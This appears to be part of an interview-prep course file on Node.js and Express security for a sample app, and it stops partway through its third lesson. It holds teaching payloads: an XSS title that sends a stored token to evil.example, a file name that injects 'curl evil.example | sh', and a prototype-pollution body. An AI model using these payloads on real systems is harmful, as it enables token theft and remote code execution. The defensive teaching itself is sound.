// Chapter 11 — Node.js & Express Security
COURSE.register({
  id: "ch11",
  title: "Node.js & Express Security",
  priority: "Must know",
  ticket: `<p><b>From:</b> Priya · <b>To:</b> you · <b>Ticket:</b> TF-111</p>
    <p>Our first customer's security team sent a questionnaire before they sign. Their top asks: (1) map TaskFlow against the <b>OWASP API Security Top 10</b>; (2) show we're safe from injection and XSS (the React team renders task titles); (3) security headers, a CORS allowlist, request size limits and <b>rate limiting on login</b> (someone already tried 4,000 passwords against our staging box last night); (4) the attachments feature and the new "webhook URL" setting must not let anyone read our server files or poke our internal network; (5) review the old <code>legacy-reports</code> service an intern wrote; I counted at least ten problems. Don't add Helmet or other packages yet; show me you know what they do first.</p>`,
  intro: `<p>Security interviews for Node roles are less about memorising attack names and more about <b>where</b> in an Express app each defence lives, and <b>why</b> a popular fix doesn't do what people think (CORS isn't auth, <code>async</code> doesn't protect you from ReDoS, escaping isn't validation). This chapter maps TaskFlow to the OWASP API Security Top 10 (2023), covers injection, XSS and CSRF, adds hand-rolled security headers, a CORS allowlist and a login rate limiter to <code>project/api</code>, then handles uploads, path traversal and SSRF, and ends with a gauntlet review of a deliberately broken service. Every Node example ran on Node 22.23.4; all secrets are dummy values.</p>`,
  lessons: [
    // ───────────────────────── Lesson 1
    {
      id: "owasp-api-top10",
      title: "The OWASP API Security Top 10, mapped to TaskFlow",
      priority: "Must know",
      crash: true,
      minutes: 14,
      blocks: [
        { type: "predict", question: "Which of these is the #1 risk (API1) in the OWASP API Security Top 10 (2023)?",
          code: `A) SQL injection
B) Broken Object Level Authorization (BOLA)
C) Cross-site scripting (XSS)
D) Missing rate limiting`,
          options: ["A) SQL injection", "B) BOLA", "C) XSS", "D) Missing rate limiting"], answer: 1,
          explain: `<b>BOLA</b> (changing an id in the URL to reach someone else's object) is API1:2023. Injection isn't even its own item in the API list: it's covered under general input handling and the classic OWASP Top 10 (A03). Rate limiting falls under API4 "Unrestricted Resource Consumption". APIs are mostly broken by <b>authorization</b> mistakes, which is why chapter 10 put ownership checks in the service.` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>"How do you secure a Node API?" is open-ended on purpose. Strong candidates answer with a structure, not a list of npm packages. The OWASP API Top 10 gives you that structure, and it's what customer security questionnaires (like Priya's) refer to.</p>` },
        { type: "text", html: `<p><b>OWASP</b> (Open Worldwide Application Security Project) is a non-profit that publishes free security guidance. It has two lists you should not mix up:</p>
          <ul><li>The <b>OWASP Top 10</b> (web apps in general: injection, XSS, misconfiguration…).</li>
          <li>The <b>OWASP API Security Top 10</b> (latest edition 2023), focused on APIs like TaskFlow's.</li></ul>
          <p>A <b>threat model</b> is a short answer to "what are we protecting, from whom, and how could they get in?". The table below is TaskFlow's first threat model: each risk, what it looks like for us, and where the defence lives.</p>` },
        { type: "table", head: ["OWASP API 2023", "What it means", "TaskFlow example", "Where we defend"], rows: [
          ["API1 Broken Object Level Authorization", "User reaches another user's object by id", "Bob GETs <code>/v1/tasks/1</code> (Alice's)", "Service ownership check, 404 (ch10)"],
          ["API2 Broken Authentication", "Weak login, tokens or credential handling", "Unlimited password guesses; unpinned JWT alg", "scrypt + pinned HS256 (ch10), login rate limit (lesson 3)"],
          ["API3 Broken Object Property Level Authorization", "Reading or writing fields you shouldn't (mass assignment, over-exposure)", "<code>PATCH {\"ownerId\": 2}</code>; returning <code>passwordHash</code>", "Allowlisted DTOs (ch07), never serialise the user row"],
          ["API4 Unrestricted Resource Consumption", "No limits on size, rate, page size, cost", "10 MB JSON body; <code>?limit=1000000</code>", "<code>express.json({limit})</code>, MAX_PAGE_SIZE, rate limits"],
          ["API5 Broken Function Level Authorization", "Normal user calls admin functions", "Member calls <code>DELETE /v1/admin/users/3</code>", "Role check middleware → 403 (ch10)"],
          ["API6 Unrestricted Access to Sensitive Business Flows", "Automating a flow that hurts the business", "Script mass-creates free trial accounts", "Rate limits per account/IP, CAPTCHA, anomaly alerts"],
          ["API7 Server Side Request Forgery", "Server fetches an attacker-chosen URL", "Webhook URL = cloud metadata address", "URL + resolved IP allowlist (lesson 4)"],
          ["API8 Security Misconfiguration", "Defaults, verbose errors, missing headers, open CORS", "Stack traces in 500s; <code>X-Powered-By</code>", "Problem Details without 5xx detail, headers (lesson 3)"],
          ["API9 Improper Inventory Management", "Forgotten old versions, hosts and docs", "<code>/v0</code> still live without auth", "List every route/version; retire old ones"],
          ["API10 Unsafe Consumption of APIs", "Trusting third-party API responses blindly", "Rendering a partner's task data as HTML", "Validate and time-limit upstream data like user input"],
        ] },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>Think of the API as a public npm package that anyone can call with any arguments, not as a backend for "your" React app. In Angular you trust your own components to pass sane inputs; a server can't. <b>Where it breaks:</b> the frontend's validation, hidden buttons and route guards don't exist for an attacker with <code>curl</code>. Every row in the table is a server-side defence.</p>` },
        { type: "stepper", title: "Defence in depth: one request through TaskFlow's layers", note: "Each layer stops a different class of attack. No single layer is \"the security\".",
          steps: [
            { label: "Edge", html: "TLS terminates at the load balancer; HSTS tells browsers to stay on HTTPS. Body size and connection limits stop the cheapest floods.", lanes: { edge: ["TLS", "size limits"], app: [], data: [] } },
            { label: "Global middleware", html: "<code>securityHeaders</code>, <code>cors</code> allowlist, <code>express.json({ limit: '100kb' })</code>. Bad JSON → 400, too big → 413.", lanes: { edge: ["✓"], app: ["headers", "CORS", "json limit"], data: [] } },
            { label: "Route guards", html: "<code>rateLimit</code> on <code>/v1/auth</code> (API2/API4). <code>requireAuth</code> on <code>/v1/tasks</code> → 401 if the token is missing or tampered.", lanes: { edge: ["✓"], app: ["rateLimit", "requireAuth"], data: [] } },
            { label: "Validation", html: "The controller parses an allowlisted DTO: unknown fields like <code>ownerId</code> are dropped, types are checked (stops <code>{\"$ne\": null}</code>).", lanes: { edge: ["✓"], app: ["DTO allowlist"], data: [] } },
            { label: "Service", html: "Ownership and role checks (API1, API5): other users' tasks → 404.", lanes: { edge: ["✓"], app: ["✓"], data: ["owner check"] } },
            { label: "Repository", html: "Parameterized SQL only (injection). The DB user can read/write TaskFlow tables but not drop them (least privilege, lesson 5).", lanes: { edge: ["✓"], app: ["✓"], data: ["? params", "least privilege"] } },
            { label: "Response", html: "Problem Details without stack traces for 5xx (API8); <code>requestId</code> for support; security headers on errors too.", lanes: { edge: ["✓"], app: ["✓"], data: ["✓ safe error"] } },
          ] },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "Answering \"how do you secure an API?\" with \"I use Helmet and JWT\": tools, not a model.",
          "Confusing the OWASP Top 10 (web) with the OWASP API Security Top 10 (APIs).",
          "Assuming authenticated = authorized; most API breaches are BOLA/BFLA by logged-in users.",
          "Forgetting inventory: an old <code>/v0</code> or staging host without the new checks.",
        ] },
        { type: "interviewer", level: "Intermediate", priority: "Must know", q: "How would you secure a new Express API? Walk me through it.",
          short: `<p>I start from the OWASP API Top 10 and go layer by layer. Authentication middleware on protected routers; authorization (ownership and roles) in the service, with 404 for other users' objects. Allowlisted input validation and output DTOs so no mass assignment or field leaks. Limits: body size, page size, rate limits on login and expensive endpoints. Parameterized queries. Security headers, a strict CORS allowlist, no stack traces in responses. Secrets from the environment with least-privilege DB users, <code>npm audit</code> in CI, and logging for auth failures. Then I'd test it: two-user tests for every id route.</p>`,
          wrong: `<p>"Add Helmet, CORS and JWT and it's secure." Those help with a few rows of the table; none of them stops BOLA, mass assignment or injection.</p>`,
          followup: `<p>Which of those would you do first on a legacy API with no time? (Authorization on id routes and parameterized queries: highest impact.)</p>` },
        { type: "exercise", kind: "guided", title: "Threat-model one endpoint", html: `<p>Take <code>PATCH /v1/tasks/:id</code>. For each of API1, API3, API4 and API8, write one attack and the TaskFlow line of defence.</p>`,
          solution: `<p><b>API1:</b> Bob patches task 1 → service ownership check → 404.<br><b>API3:</b> <code>{"ownerId": 2, "status": "done"}</code> → DTO only accepts <code>title</code>/<code>status</code>.<br><b>API4:</b> 50 MB title → <code>express.json</code> 100 kb limit → 413; title max length in validation → 422.<br><b>API8:</b> DB error → 500 Problem Details without the SQL message.</p>` },
        { type: "exercise", kind: "independent", title: "Inventory check", html: `<p>Write a 10-line script that imports <code>createApp</code> from <code>project/api</code> and prints every route Express knows about. Which ones are public (no <code>requireAuth</code>)? Is that the list you expected?</p>`,
          solution: `<p>Express 5 has no public route-listing API; the reliable answer is to keep an explicit list (an OpenAPI file) and test it. For TaskFlow, the public routes are <code>GET /health</code>, <code>POST /v1/auth/register</code> and <code>POST /v1/auth/login</code>; everything under <code>/v1/tasks</code> sits behind <code>requireAuth</code> at the router mount, so a new task route can't forget it. The lesson: inventory (API9) is a document plus tests, not something you discover by poking framework internals.</p>` },
        { type: "quiz", questions: [
          { q: "Mass assignment (<code>{\"role\":\"admin\"}</code> in a PATCH body) is which OWASP API 2023 risk?", options: ["API1 BOLA", "API3 Broken Object Property Level Authorization", "API7 SSRF", "API9 Inventory"], answer: 1, explain: "API3 covers both writing properties you shouldn't (mass assignment) and reading them (excessive data exposure)." },
          { q: "A member calls an admin-only endpoint and it works. Which risk?", options: ["API5 Broken Function Level Authorization", "API1 BOLA", "API2 Broken Authentication", "API6 Sensitive Business Flows"], answer: 0, explain: "Function level = which operations a role may call. BOLA is about which objects." },
          { q: "Where should TaskFlow's ownership check live?", options: ["React route guard", "CORS config", "Service layer", "Error handler"], answer: 2, explain: "It depends on data (the task's owner) and must hold for every caller of the service, not just HTTP." },
          { q: "No maximum <code>limit</code> on list endpoints is mainly…", options: ["API4 Unrestricted Resource Consumption", "API8 Misconfiguration", "API10 Unsafe Consumption", "Not a security issue"], answer: 0, explain: "One request asking for a million rows costs CPU, memory and DB time: resource consumption." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Use the OWASP API Security Top 10 (2023) as the structure for security answers.",
          "API1 BOLA, API3 property-level and API5 function-level are all authorization: most real breaches.",
          "Defence in depth: edge, middleware, validation, service, data, response.",
          "Frontend checks are UX; every rule is enforced again on the server.",
          "Inventory matters: forgotten versions and hosts are attack surface.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Name all ten OWASP API 2023 risks and give a TaskFlow example of each.",
          "Say in which Express layer each defence lives.",
          "Threat-model a single endpoint in under two minutes.",
        ] },
        { type: "refs", links: [
          { title: "OWASP API Security Top 10 (2023)", url: "https://owasp.org/API-Security/editions/2023/en/0x11-t10/" },
          { title: "OWASP Top 10 (web applications)", url: "https://owasp.org/www-project-top-ten/" },
          { title: "Express: Security best practices", url: "https://expressjs.com/en/advanced/best-practice-security.html" },
          { title: "Node.js: Security best practices", url: "https://nodejs.org/en/learn/getting-started/security-best-practices" },
        ] },
      ],
    },

    // ───────────────────────── Lesson 2
    {
      id: "injection-xss-csrf",
      title: "Injection, XSS, CSRF and prototype pollution",
      priority: "Must know",
      crash: true,
      minutes: 18,
      blocks: [
        { type: "predict", question: "TaskFlow merges a user's JSON settings into a defaults object with this hand-written deep merge. What does the last line print?",
          code: `function merge(target, src) {
  for (const key in src) {
    if (typeof src[key] === "object" && src[key] !== null) {
      target[key] ??= {};
      merge(target[key], src[key]);
    } else target[key] = src[key];
  }
  return target;
}
const body = JSON.parse('{"title":"hi","__proto__":{"isAdmin":true}}');
merge({}, body);
const someUser = {};
console.log(someUser.isAdmin);`,
          options: ["undefined", "true", "TypeError", "false"], answer: 1,
          explain: `<code>JSON.parse</code> creates an <b>own</b> property called <code>"__proto__"</code>. The merge then reads <code>target["__proto__"]</code>, which is <code>Object.prototype</code>, and copies <code>isAdmin: true</code> onto it. Now <b>every</b> plain object in the process "has" <code>isAdmin</code>. That's <b>prototype pollution</b>, a JavaScript-specific injection bug.` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>Injection is the oldest bug class and still the most-asked: "how do you prevent SQL injection?", "what is XSS and whose job is it in a React + Express app?", "do you need CSRF protection with JWTs?". The trap is answering with one tool ("I use an ORM", "React escapes everything") instead of the rule: <b>never let data be interpreted as code</b>.</p>` },
        { type: "text", html: `<p><b>Injection</b> happens when untrusted data is glued into something that gets <i>interpreted</i>: a SQL string, a shell command, a MongoDB filter, HTML, a regex, a file path. The fix is always the same idea: keep <b>code</b> and <b>data</b> in separate channels.</p>
          <ul><li><b>SQL</b>: parameterized queries (<code>?</code> / <code>$1</code> placeholders). Identifiers like sort columns can't be parameters: map them through an allowlist (ch08).</li>
          <li><b>NoSQL</b>: check types so <code>{"$ne": null}</code> can't become an operator (ch09).</li>
          <li><b>Shell / OS command</b>: don't build command strings. Use <code>execFile</code>/<code>spawn</code> with an <b>argument array</b> and no shell, so <code>; rm -rf ~</code> is just a weird file name.</li>
          <li><b>Prototype pollution</b>: block <code>__proto__</code>, <code>constructor</code>, <code>prototype</code> keys in merges, use <code>Object.create(null)</code> or a <code>Map</code> for user-keyed data, or <code>structuredClone</code>/validated DTOs instead of deep-merging raw bodies.</li>
          <li><b>ReDoS</b> (regular-expression denial of service): a badly written regex like <code>/^(a+)+$/</code> on attacker input can take exponential time and <b>block the event loop</b> (ch02). <code>async</code> won't help: regex matching is synchronous CPU work. Keep regexes simple and limit input length first.</li></ul>
          <p><b>XSS</b> (cross-site scripting): attacker-controlled text ends up running as script in another user's browser. Stored XSS for TaskFlow = a task title containing <code>&lt;img onerror=…&gt;</code> that a teammate's browser renders as HTML. The script then runs with that user's privileges, e.g. reads a token from <code>localStorage</code>.</p>
          <ul><li>Primary defence: <b>output encoding</b> where the data is rendered. React's <code>{title}</code> escapes automatically; <code>dangerouslySetInnerHTML</code>, Angular's <code>bypassSecurityTrust…</code>, <code>innerHTML</code> and server-built HTML strings don't.</li>
          <li>Second layer: a <b>Content-Security-Policy</b> (CSP) header that blocks inline scripts and unknown origins.</li>
          <li>Input validation (max length, allowed characters) helps but isn't the XSS fix: a title may legitimately contain <code>&lt;</code>.</li></ul>
          <p><b>CSRF</b> (cross-site request forgery): a different site makes the victim's browser send a request that automatically carries the victim's <b>cookies</b>. TaskFlow uses <code>Authorization: Bearer</code> headers, which browsers never add on their own, so CSRF doesn't apply to the API today. The moment you move tokens into cookies (ch10 lesson 4), you need SameSite plus a CSRF token or an Origin check on state-changing requests.</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>You already rely on Angular's sanitizer and React's JSX escaping: that's output encoding, done for you in one context (HTML text). <b>Where it breaks:</b> the server has many interpreters (SQL, shell, file paths, regex, HTML emails, CSV exports opened in Excel) and no framework escapes all of them. You choose the safe API per interpreter.</p>` },
        { type: "diagram", html: `<table class="tbl"><thead><tr><th>Interpreter</th><th>Untrusted data glued in</th><th>Safe channel</th></tr></thead><tbody>
          <tr><td>SQL</td><td><code>"… WHERE title = '" + q + "'"</code></td><td><code>db.prepare("… WHERE title = ?").all(q)</code></td></tr>
          <tr><td>Shell</td><td><code>exec("convert " + name + " out.png")</code></td><td><code>execFile("convert", [name, "out.png"])</code></td></tr>
          <tr><td>Mongo filter</td><td><code>find({ email: req.body.email })</code></td><td><code>typeof email === "string"</code> first</td></tr>
          <tr><td>HTML</td><td><code>el.innerHTML = title</code></td><td><code>el.textContent = title</code> / JSX <code>{title}</code></td></tr>
          <tr><td>Object keys</td><td>deep-merge of a raw body</td><td>DTO allowlist / <code>Map</code></td></tr>
          </tbody></table>`,
          caption: "Every injection fix is the same move: put data in a channel the interpreter never executes. The left column mixes code and data in one string; the right column passes data separately." },
        { type: "code", lang: "js", run: true, label: "Pure JS (runs in your browser)", code: `const escapeHtml = (s) => String(s).replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]);
const title = \`<img src=x onerror="fetch('https://evil.example/?t='+localStorage.token)">\`;
console.log("unsafe:", \`<li>\${title}</li>\`);
console.log("safe:  ", \`<li>\${escapeHtml(title)}</li>\`);`,
          output: `unsafe: <li><img src=x onerror="fetch('https://evil.example/?t='+localStorage.token)"></li>
safe:   <li>&lt;img src=x onerror=&quot;fetch(&#39;https://evil.example/?t=&#39;+localStorage.token)&quot;&gt;</li>`,
          note: "This is what React's JSX does for text. The API stores the title as-is (it's data); encoding happens at render time, for the context (HTML here)." },
        { type: "code", lang: "node", label: "Reference: shell injection (not run: needs ImageMagick)", code: `import { exec, execFile } from "node:child_process";
const name = req.body.fileName; // attacker sends: "x.png; curl evil.example | sh"

exec(\`convert \${name} thumb.png\`);            // ✗ a shell parses the string: the curl runs
execFile("convert", [name, "thumb.png"]);       // ✓ no shell: name is one argument, the ";" is just text` },
        { type: "list", style: "mistakes", title: "Common mistakes", items: [
          "\"I use an ORM, so I'm safe from SQL injection\": raw query helpers and dynamic <code>ORDER BY</code> still inject.",
          "Sanitising input with a blacklist (strip <code>&lt;script&gt;</code>) instead of encoding output for its context.",
          "<code>exec()</code> or <code>shell: true</code> with any user-derived string.",
          "Deep-merging <code>req.body</code> into config or defaults (prototype pollution).",
          "\"We use JWT so CSRF can't happen\": true only while the token isn't in a cookie.",
          "Thinking <code>async</code> protects against ReDoS; regex matching blocks the event loop.",
        ] },
        { type: "interviewer", level: "Intermediate", priority: "Must know", q: "In a React + Express app, whose job is XSS prevention?",
          short: `<p>Both, in layers. The main fix is output encoding where the data is rendered, so in React that means plain JSX and never <code>dangerouslySetInnerHTML</code> with user data unless it's sanitised with a proper library. The API stores data as data and doesn't build HTML; if the server renders HTML or emails, it encodes there. The API also sends a strict CSP and validates lengths. And we keep tokens out of <code>localStorage</code> where possible, so if XSS slips through, the damage is smaller.</p>`,
          wrong: `<p>"The backend strips HTML tags from all input." It breaks legitimate text, misses other contexts (attributes, URLs, CSV) and gives false confidence.</p>` },
        { type: "interviewer", level: "Senior", priority: "Should know", q: "What is prototype pollution, and how do you prevent it in Node?",
          short: `<p>It's when attacker-controlled keys like <code>__proto__</code> or <code>constructor.prototype</code> get written through a merge, set-by-path or clone helper, so a property lands on <code>Object.prototype</code> and appears on every object. Effects range from logic bypasses (<code>isAdmin</code>) to crashes or even code execution via gadget libraries. Prevent it by not deep-merging raw input: validate into an allowlisted DTO, block the dangerous keys in any merge helper, use <code>Map</code> or <code>Object.create(null)</code> for user-keyed data, and keep libraries patched since many CVEs were in merge utilities. <code>node --disable-proto=delete</code> removes the <code>__proto__</code> accessor as extra hardening.</p>` },
        { type: "bughunt", html: `<p>A teammate added a search endpoint. Find two injection bugs.</p>`,
          code: `app.get("/v1/tasks/search", requireAuth(config), (req, res) => {
  const q = req.query.q;
  const re = new RegExp(q, "i");                         // match titles
  const rows = db.prepare(
    \`SELECT * FROM tasks WHERE owner_id = \${req.user.id} ORDER BY \${req.query.sort}\`
  ).all();
  res.json(rows.filter((t) => re.test(t.title)));
});`,
          hint: "Two different interpreters get raw input: one is SQL, the other runs on the event loop.",
          answer: `<p><b>1. SQL injection via <code>sort</code></b>: <code>ORDER BY</code> takes an identifier, so it can't be a placeholder. Map it: <code>const SORTS = { created: "created_at", title: "title" }; const col = SORTS[req.query.sort] ?? "created_at";</code>. (Use <code>?</code> for <code>owner_id</code> too; it's safe today only because the id comes from a verified number.)<br><b>2. Regex injection / ReDoS via <code>q</code></b>: <code>q = "(a+)+$"</code> with a long title can block the event loop for seconds, and <code>q = "["</code> throws (500). Escape it (<code>q.replace(/[.*+?^\${}()|[\\]\\\\]/g, "\\\\$&amp;")</code>) or use <code>title LIKE ?</code> in SQL with a length limit on <code>q</code>.</p>` },
        { type: "exercise", kind: "guided", title: "Make the merge safe", html: `<p>Fix the <code>merge</code> from the puzzle so <code>__proto__</code>, <code>constructor</code> and <code>prototype</code> keys are ignored, and it only walks the source's <b>own</b> keys.</p>`,
          solution: `<pre><code>const BAD = new Set(["__proto__", "constructor", "prototype"]);
function merge(target, src) {
  for (const key of Object.keys(src)) {          // own keys only
    if (BAD.has(key)) continue;
    const v = src[key];
    if (typeof v === "object" &amp;&amp; v !== null) merge(target[key] ??= {}, v);
    else target[key] = v;
  }
  return target;
}</code></pre><p>Better still for TaskFlow: don't merge bodies at all; parse them into an allowlisted DTO (ch07).</p>` },
        { type: "exercise", kind: "independent", title: "CSRF decision", html: `<p>The React team wants to move TaskFlow's access token into an HttpOnly cookie. List exactly what must change on the API so CSRF stays impossible.</p>`,
          solution: `<p>Cookie: <code>HttpOnly; Secure; SameSite=Lax</code> (or Strict), <code>Path=/v1</code>. No state changes on GET. For POST/PATCH/DELETE: check the <code>Origin</code> header against the allowlist and require a CSRF token (double-submit cookie or synchronizer token) or a custom header like <code>X-Requested-With</code> that cross-site forms can't send without a CORS preflight. CORS must not allow credentials from arbitrary origins. And XSS still needs fixing: a script on our own origin passes all of these checks.</p>` },
        { type: "quiz", questions: [
          { q: "Why can't <code>ORDER BY ?</code> be parameterized?", options: ["SQLite bug", "Placeholders bind values, not identifiers like column names", "It can, always", "ORDER BY is unsafe"], answer: 1, explain: "Map user choices to known column names through an allowlist." },
          { q: "Which call is safe with an attacker-chosen file name?", options: ["<code>exec(`zip out.zip ${name}`)</code>", "<code>execFile('zip', ['out.zip', name])</code>", "<code>spawn(`zip out.zip ${name}`, { shell: true })</code>", "<code>execSync('zip ' + name)</code>"], answer: 1, explain: "No shell, argument array: the name can't become a second command. (A name starting with <code>-</code> can still be read as an option by some tools; use <code>--</code>.)" },
          { q: "TaskFlow sends tokens in the Authorization header. Is classic CSRF a risk?", options: ["Yes, always", "No: browsers don't attach that header cross-site automatically", "Only on GET", "Only with HTTP/2"], answer: 1, explain: "CSRF abuses ambient credentials (cookies, basic auth). It returns when tokens move into cookies." },
          { q: "Best primary defence against stored XSS in task titles?", options: ["Strip &lt; and &gt; on input", "Encode output for its context when rendering", "CORS allowlist", "Rate limiting"], answer: 1, explain: "Encoding at render time is the fix; CSP and validation are extra layers." },
          { q: "<code>/^(a+)+$/.test(longInput)</code> hangs the server. Why doesn't <code>await</code> help?", options: ["It does help", "Regex matching is synchronous CPU work on the main thread", "Regex runs in libuv", "Only in Express 4"], answer: 1, explain: "ReDoS blocks the event loop like any CPU loop; limit input length and avoid nested quantifiers." },
        ] },
        { type: "list", style: "takeaways", title: "Takeaways", items: [
          "Injection = data interpreted as code; fix by separating channels (params, arg arrays, typed DTOs).",
          "XSS is fixed by context-aware output encoding, backed by CSP.",
          "CSRF needs ambient credentials (cookies); Bearer headers avoid it, cookies need SameSite + token/Origin check.",
          "Prototype pollution is JS-specific: never deep-merge raw input.",
          "ReDoS blocks the event loop; async doesn't help.",
        ] },
        { type: "list", style: "checklist", title: "You can now…", items: [
          "Explain SQL, shell, NoSQL, regex and prototype-pollution injection with a fix for each.",
          "Say who prevents XSS in React + Express and how.",
          "Decide when CSRF protection is needed and what it takes.",
        ] },
        { type: "refs", links: [
          { title: "OWASP Cheat Sheet: Injection Prevention", url: "https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html" },
          { title: "OWASP Cheat Sheet: Cross Site Scripting Prevention", url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html" },
          { title: "OWASP Cheat Sheet: CSRF Prevention", url: "https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html" },
          { title: "OWASP Cheat Sheet: Prototype Pollution Prevention", url: "https://cheatsheetseries.owasp.org/cheatsheets/Prototype_Pollution_Prevention_Cheat_Sheet.html" },
          { title: "Node.js: child_process.execFile", url: "https://nodejs.org/api/child_process.html#child_processexecfilefile-args-options-callback" },
        ] },
      ],
    },

    // ───────────────────────── Lesson 3
    {
      id: "headers-cors-limits",
      title: "Security headers, CORS, body limits and rate limiting",
      priority: "Must know",
      crash: true,
      minutes: 18,
      blocks: [
        { type: "predict", question: "TaskFlow sets <code>Access-Control-Allow-Origin: https://app.taskflow.example</code>. An attacker runs this from their terminal. What happens?",
          code: `curl -X DELETE https://api.taskflow.example/v1/tasks/7 \\
  -H "Authorization: Bearer <stolen token>" \\
  -H "Origin: https://evil.example"`,
          options: ["Blocked by CORS: 403", "The request runs normally; CORS is enforced only by browsers", "curl refuses without a preflight", "The server returns 401"], answer: 1,
          explain: `CORS is a <b>browser</b> rule about which origins may <i>read</i> responses. curl, Postman and servers ignore it. If the token is valid, the delete happens. Authentication and authorization protect the API; CORS only stops other <i>websites</i> from reading your responses in a victim's browser.` },
        { type: "callout", kind: "why", title: "Why this matters", html: `<p>"What does Helmet do?", "How does CORS protect your API?" and "how would you rate-limit login?" are standard mid-level questions. Helmet answers are usually vague, CORS answers are usually wrong, and rate-limit answers usually forget that there's more than one server.</p>` },
        { type: "text", html: `<p><b>Security headers</b> are response headers that tell the <b>browser</b> to switch on protections. <a href="https://helmetjs.github.io/">Helmet</a> is a popular Express middleware that sets about a dozen of them with sensible defaults. For a JSON API the useful core is small, so TaskFlow sets them itself (no new dependency):</p>
          <ul><li><code>Content-Security-Policy: default-src 'none'; frame-ancestors 'none'</code>: if a response is ever rendered as a page, it may load nothing and can't be framed (clickjacking).</li>
          <li><code>X-Content-Type-Options: nosniff</code>: the browser must trust our <code>Content-Type</code> and not guess that JSON is HTML or script.</li>
          <li><code>Strict-Transport-Security</code> (HSTS): only use HTTPS for this host in future. Ignored over plain HTTP, so it's harmless in dev.</li>
          <li><code>Referrer-Policy: no-referrer</code>, <code>Cross-Origin-Resource-Policy: same-origin</code>.</li>
          <li>And remove <code>X-Powered-By: Express</code> (<code>app.disable("x-powered-by")</code>): it only helps attackers fingerprint you.</li></ul>
          <p><b>CORS</b> (Cross-Origin Resource Sharing, ch05) lets a server <i>relax</i> the browser's same-origin policy for chosen origins. TaskFlow echoes the <code>Origin</code> only if it's in the allowlist, answers preflight <code>OPTIONS</code> requests, and sends <code>Vary: Origin</code> so a cache doesn't serve one origin's answer to another. Never reflect any origin together with <code>Access-Control-Allow-Credentials: true</code>: that lets every website read your users' data.</p>
          <p><b>Body limits</b>: <code>express.json()</code> rejects bodies over <code>100kb</code> by default with <b>413</b>; TaskFlow sets it explicitly so it's visible. Also cap string lengths, page sizes, file sizes and the number of array items.</p>
          <p><b>Rate limiting</b> counts requests per key (IP, user id, API key) per time window and answers <b>429 Too Many Requests</b> with <code>Retry-After</code>. On login, it turns 4,000 guesses per minute into 10 per 15 minutes. TaskFlow's version is a fixed window in a <code>Map</code>, which only works for one process: with several instances behind a load balancer you need a shared store such as Redis (ch13), and you must set Express's <code>trust proxy</code> correctly or every user shares the proxy's IP, or an attacker spoofs <code>X-Forwarded-For</code>.</p>` },
        { type: "callout", kind: "analogy", title: "Frontend analogy", html: `<p>Security headers are like the <code>angular.json</code> / Vite config of the browser: you don't write the protection, you switch on what the platform already has. <b>Where it breaks:</b> headers only protect <b>browsers</b>. A Python script, a mobile app or curl ignores CSP and CORS entirely, so headers never replace authentication, authorization or rate limits.</p>` },
        { type: "code", lang: "js", label: "project/api/src/middleware/security.js", code: `// Helmet-style headers for a JSON API, hand-rolled (zero deps, D1). An API serves no HTML, so CSP can deny everything.
export function securityHeaders(req, res, next) {
  res.set({
    "Content-Security-Policy": "default-src 'none'; frame-ancestors 'none'",
    "X-Content-Type-Options": "nosniff",
    "Referrer-Policy": "no-referrer",
    "Cross-Origin-Resource-Policy": "same-origin",
    "Strict-Transport-Security": "max-age=31536000; includeSubDomains", // browsers ignore it over plain http
  });
  next();
}

// CORS allowlist. CORS is not authentication: it only tells browsers which other origins may READ responses.
export function cors({ origins }) {
  const allowed = new Set(origins);
  return (req, res, next) => {
    const origin = req.get("origin");
    res.vary("Origin"); // caches must not reuse one origin's answer for another
    if (origin && allowed.has(origin)) {
      res.set("Access-Control-Allow-Origin", origin); // echo only allowlisted origins, never "*" + credentials
      if (req.method === "OPTIONS") {
        res.set({ "Access-Control-Allow-Methods": "GET,POST,PATCH,DELETE", "Access-Control-Allow-Headers": "Content-Type,Authorization", "Access-Control-Max-Age": "600" });
        return res.sendStatus(204);
      }
    }
    next();
  };
}

// Fixed-window rate limit per client IP.
// ponytail: in-memory Map, per process. Behind a load balancer use a shared store (Redis) and set "trust proxy" correctly.
export function rateLimit({ windowMs, max }) {
  const hits = new Map(); // ip -> { count, resetAt }
  return (req, res, next) => {
    const now = Date.now();
    if (hits.size > 10_000) for (const [ip, e] of hits) if (e.resetAt <= now) hits.delete(ip); // stop unbounded growth
    let h = hits.get(req.ip);
    if (!h || h.resetAt <= now) hits.set(req.ip, (h = { count: 0, resetAt: now + windowMs }));
    h.count++;
    res.set("RateLimit-Remaining", String(Math.max(0, max - h.count)));
    if (h.count > max) {
      res.set("Retry-After", String(Math.ceil((h.resetAt - now) / 1000)));
      throw new AppError(429, "Too many requests, try again later");
    }
    next();
  };
}`,
          note: "Wired in src/app.js: securityHeaders and cors right after requestId (so even 404s and errors get headers), rateLimit only on /v1/auth. Config adds CORS_ORIGINS (dev default http://localhost:5173, empty in production) and AUTH_RATE_LIMIT (default 10 per 15 min)." },
        { type: "code", lang: "bash", label: "Run it", code: `cd project/api
node security-smoke.mjs`,
          output: `GET /health → 200 content-security-policy: default-src 'none'; frame-ancestors 'none' | x-content-type-options: nosniff | x-powered-by: null
preflight from React app → 204 access-control-allow-origin: http://localhost:5173 | access-control-allow-methods: GET,POST,PATCH,DELETE
GET from evil.example → 200 access-control-allow-origin: null | vary: Origin
150 KB JSON body → 413
login attempt 1 → 401 ratelimit-remaining: 2 | retry-after: null
login attempt 2 → 401 ratelimit-remaining: 1 | retry-after: null
login attempt 3 → 401 ratelimit-remaining: 0 | retry-after: null
login attempt 4 → 429 ratelimit-remaining: 0 | retry-after: 898`,
          note: "AUTH_RATE_LIMIT=3 in this script. Note the evil.example request still got 200: the server answered, but without an Allow-Origin header a browser would hide the response from that page's JavaScript. The 413 comes from express.json before the limiter runs, so it isn't counted. Retry-After counts down from 900 s, so your number will differ by a second or two." },
